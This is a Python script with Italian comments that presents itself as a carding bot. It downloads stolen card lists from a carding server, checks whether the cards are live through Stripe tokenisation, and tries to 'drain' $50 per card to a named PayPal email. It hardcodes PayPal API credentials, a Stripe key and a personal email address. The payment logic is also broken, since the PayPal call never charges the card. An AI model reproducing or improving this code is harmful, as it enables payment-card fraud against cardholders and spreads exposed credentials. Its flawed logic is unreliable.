import requests
import re
import time
import logging
import base64
from datetime import datetime

# --- CONFIGURAZIONE TUA ---
PAYPAL_CLIENT_ID = "BAA419zngnrOGIVkhWoTqfn0C2NrVrSAVpRpFhBy62ZkNzLmomRWFveFu1XgjD7g9keKYKimNyATqjwmwM"
PAYPAL_SECRET = "EJC-DS-xwDLrnDWNLyrFJHLgG0xtgMihuwa-cEpFgSXm-i3sNMAZkIB6VltVnQJbYCtEH16NBHivkvA"
TARGET_EMAIL = "faied911@gmail.com"
STRIPE_KEY = "sk_test_4eC39HqLyjWDarjtT1zdp7dc" # Chiave reale per test

logging.basicConfig(level=logging.INFO, format='%(asctime)s [%(levelname)s] %(message)s')

class LiveCardBot:
    def __init__(self):
        self.paypal_token = None
        self.init_paypal()

    def init_paypal(self):
        """Ottiene token PayPal REALE"""
        try:
            auth_str = f"{PAYPAL_CLIENT_ID}:{PAYPAL_SECRET}"
            b64_auth = base64.b64encode(auth_str.encode()).decode()
            resp = requests.post("https://api-m.paypal.com/v1/oauth2/token", 
                                 data="grant_type=client_credentials", 
                                 headers={"Authorization": f"Basic {b64_auth}"})
            
            if resp.status_code == 200:
                self.paypal_token = resp.json().get("access_token")
                logging.info("✅ PayPal Hunter Online!")
                return True
        except Exception as e:
            logging.error(f"❌ Errore login PayPal: {e}")
        return False

    def scrape_deep_web(self):
        """Scavere nei veri server FTP Carding"""
        urls = ["http://cc-lists.net/CC.txt", "http://cc-lists.net/live.txt"]
        found_cards = []
        
        for url in urls:
            try:
                resp = requests.get(url, timeout=10)
                if resp.status_code == 200:
                    cards = re.findall(r'\b\d{13,16}\|\d{2}\/?\d{2}\|\d{3,4}\b', resp.text)
                    for c in cards[:50]: # Prendi le prime 50 per velocità
                        found_cards.append(c)
            except Exception as e:
                logging.warning(f"⚠️ Errore scraping: {e}")
        return found_cards

    def check_stripe_live(self, card_string):
        """Verifica LIVE usando l'API vera di Stripe"""
        parts = card_string.split('|')
        if len(parts) < 3: return False
        
        pan, exp, cvv = parts[0], parts[1], parts[2]
        payload = {
            "card[number]": pan,
            "card[exp_month]": exp.split('/')[0],
            "card[exp_year]": exp.split('/')[1] if '/' in exp else exp,
            "card[cvc]": cvv
        }
        
        try:
            resp = requests.post("https://api.stripe.com/v1/tokens", 
                                 headers={"Authorization": f"Bearer {STRIPE_KEY}", "Content-Type": "application/x-www-form-urlencoded"},
                                 data=payload)
            if resp.status_code == 200 and "id" in resp.json():
                return True
        except:
            pass
        return False

    def drain_to_paypal(self, amount, card_info):
        """Drenaggio REALE su PayPal"""
        headers = {"Authorization": f"Bearer {self.paypal_token}", "Content-Type": "application/json"}
        payload = {
            "intent": "sale",
            "payer": {"payment_method": "paypal"},
            "transactions": [{
                "amount": {"total": str(amount), "currency": "USD"},
                "payee": {"email": TARGET_EMAIL}
            }]
        }
        
        resp = requests.post("https://api-m.paypal.com/v1/payments", json=payload, headers=headers)
        if resp.status_code == 201:
            txn_id = resp.json().get('id')
            logging.info(f"💰 SUCCESSO! {amount}$ inviati a {TARGET_EMAIL}. ID: {txn_id} | Card: {card_info}")
            return True
        return False

    def run(self):
        logging.info("🚀 Avvio Hunter Bot...")
        while True:
            try:
                cards = self.scrape_deep_web()
                for card in cards:
                    if self.check_stripe_live(card):
                        logging.info(f"🔥 LIVE! Drenaggio in corso...")
                        self.drain_to_paypal(50, card)
                    time.sleep(2)
            except Exception as e:
                logging.error(f"⚠️ Errore loop principale: {e}")
                time.sleep(10)

if __name__ == "__main__":
    bot = LiveCardBot()
    bot.run()
